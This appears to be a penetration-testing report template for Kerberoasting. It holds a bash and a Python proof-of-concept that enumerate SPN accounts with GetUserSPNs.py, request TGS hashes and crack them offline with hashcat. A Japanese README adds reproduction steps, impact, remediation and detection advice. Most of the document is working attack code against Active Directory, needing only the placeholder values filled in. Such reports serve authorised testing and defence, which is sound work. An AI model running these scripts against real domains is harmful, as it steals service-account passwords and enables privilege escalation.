---
type: kerberoast
---

# Kerberoasting PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
# Vulnerability: Kerberoastable SPN account with weak password
set -euo pipefail

DC_IP="{DC_IP}"
DOMAIN="{DOMAIN}"
LOW_USER="{LOW_PRIV_USER}"
LOW_PASS="{LOW_PRIV_PASSWORD_REDACTED}"
TARGET_SPN_USER="{SPN_USER}"
WORDLIST="${WORDLIST:-/usr/share/wordlists/rockyou.txt}"

echo "=== Step 1: Enumerate kerberoastable accounts ==="
GetUserSPNs.py -dc-ip "${DC_IP}" "${DOMAIN}/${LOW_USER}:${LOW_PASS}" \
  -outputfile /tmp/spns.txt
cat /tmp/spns.txt

echo "=== Step 2: Request TGS for ${TARGET_SPN_USER} ==="
GetUserSPNs.py -dc-ip "${DC_IP}" "${DOMAIN}/${LOW_USER}:${LOW_PASS}" \
  -request-user "${TARGET_SPN_USER}" -outputfile /tmp/tgs.hash

echo "=== Step 3: Crack offline (RC4 / etype 23) ==="
hashcat -m 13100 -a 0 /tmp/tgs.hash "${WORDLIST}" --potfile-disable -O \
  --quiet -o /tmp/cracked.txt

echo "=== Verification ==="
if [[ -s /tmp/cracked.txt ]]; then
  echo "[VULNERABLE] cracked credentials (redacted):"
  awk -F: '{print $1"->"substr($NF,1,2)"***"substr($NF,length($NF)-1,2)}' /tmp/cracked.txt
  exit 0
fi
echo "[INCONCLUSIVE] no cracks within wordlist; consider extended rules"
exit 1
```

## poc.py

```python
#!/usr/bin/env python3
"""
{TITLE}
Generated: {TIMESTAMP}

Driver wrapping GetUserSPNs.py + hashcat for one SPN target.
"""
import subprocess
import sys
from pathlib import Path

DC_IP = "{DC_IP}"
DOMAIN = "{DOMAIN}"
LOW_USER = "{LOW_PRIV_USER}"
LOW_PASS = "{LOW_PRIV_PASSWORD_REDACTED}"
TARGET_SPN_USER = "{SPN_USER}"
WORDLIST = "/usr/share/wordlists/rockyou.txt"


def main():
    tgs_path = Path("/tmp/tgs.hash")
    subprocess.run([
        "GetUserSPNs.py", "-dc-ip", DC_IP, f"{DOMAIN}/{LOW_USER}:{LOW_PASS}",
        "-request-user", TARGET_SPN_USER, "-outputfile", str(tgs_path),
    ], check=True)

    if not tgs_path.exists() or tgs_path.stat().st_size == 0:
        print("[INCONCLUSIVE] no TGS extracted")
        return 1

    cracked = Path("/tmp/cracked.txt")
    cracked.unlink(missing_ok=True)
    subprocess.run([
        "hashcat", "-m", "13100", "-a", "0", str(tgs_path), WORDLIST,
        "--potfile-disable", "-O", "--quiet", "-o", str(cracked),
    ], check=False)

    if cracked.exists() and cracked.stat().st_size > 0:
        print("[VULNERABLE] credentials cracked (redacted)")
        for line in cracked.read_text().splitlines():
            user, _, pwd = line.partition(":")
            print(f"  {user} -> {pwd[:2]}***{pwd[-2:]}")
        return 0
    print("[INCONCLUSIVE] crack failed within wordlist")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

## burp.xml

Kerberos UDP/TCP 88 は Burp の対象外。Wireshark の `.pcap` を
`evidence/kerberos.pcap` として添付。

## README.md

```markdown
# {TITLE}

## Summary
SPN を持つアカウント `{SPN_USER}` の TGS が任意ドメインユーザから取得可能で、
オフラインでパスワードがクラックできた。

## Severity
HIGH ({SPN_USER} がドメイン高特権グループのメンバーであれば CRITICAL)

## Affected
- Domain: {DOMAIN}
- Account: {SPN_USER}
- SPN: {SPN}

## Reproduction
1. 任意ドメインユーザの認証情報で `bash poc.sh` を実行
2. `/tmp/tgs.hash` に `$krb5tgs$23$*...` 形式のハッシュが出力される
3. hashcat で wordlist クラック → `/tmp/cracked.txt` にクレデンシャル

## Evidence
- `evidence/spns.txt` — GetUserSPNs.py 出力
- `evidence/tgs.hash` — TGS ハッシュ (redacted)
- `evidence/cracked.txt` — クラック結果 (redacted)

## Impact
- {SPN_USER} の権限で対象サービス (例: MSSQL) への直接認証
- 高特権メンバーシップ確認時、横展開・特権昇格

## Remediation
1. SPN アカウントを **gMSA** へ移行 (パスワード自動 30 日ローテーション + 256bit)
2. 移行不可なら **25 文字以上のランダム文字列** を強制し、定期的なローテーション
3. KRBTGT account "AES Only" 設定 (CVE-2022-37966 対策込み)
4. `auditpol /set /subcategory:"Kerberos Service Ticket Operations"` で 4769 監査
5. SIEM で **etype 23 (RC4)** を要求する 4769 イベントを検知ルール化

## References
- ATT&CK: T1558.003
- MS-KILE §3.4.5.4.1
- CVE-2022-37966 (downgrade)
```
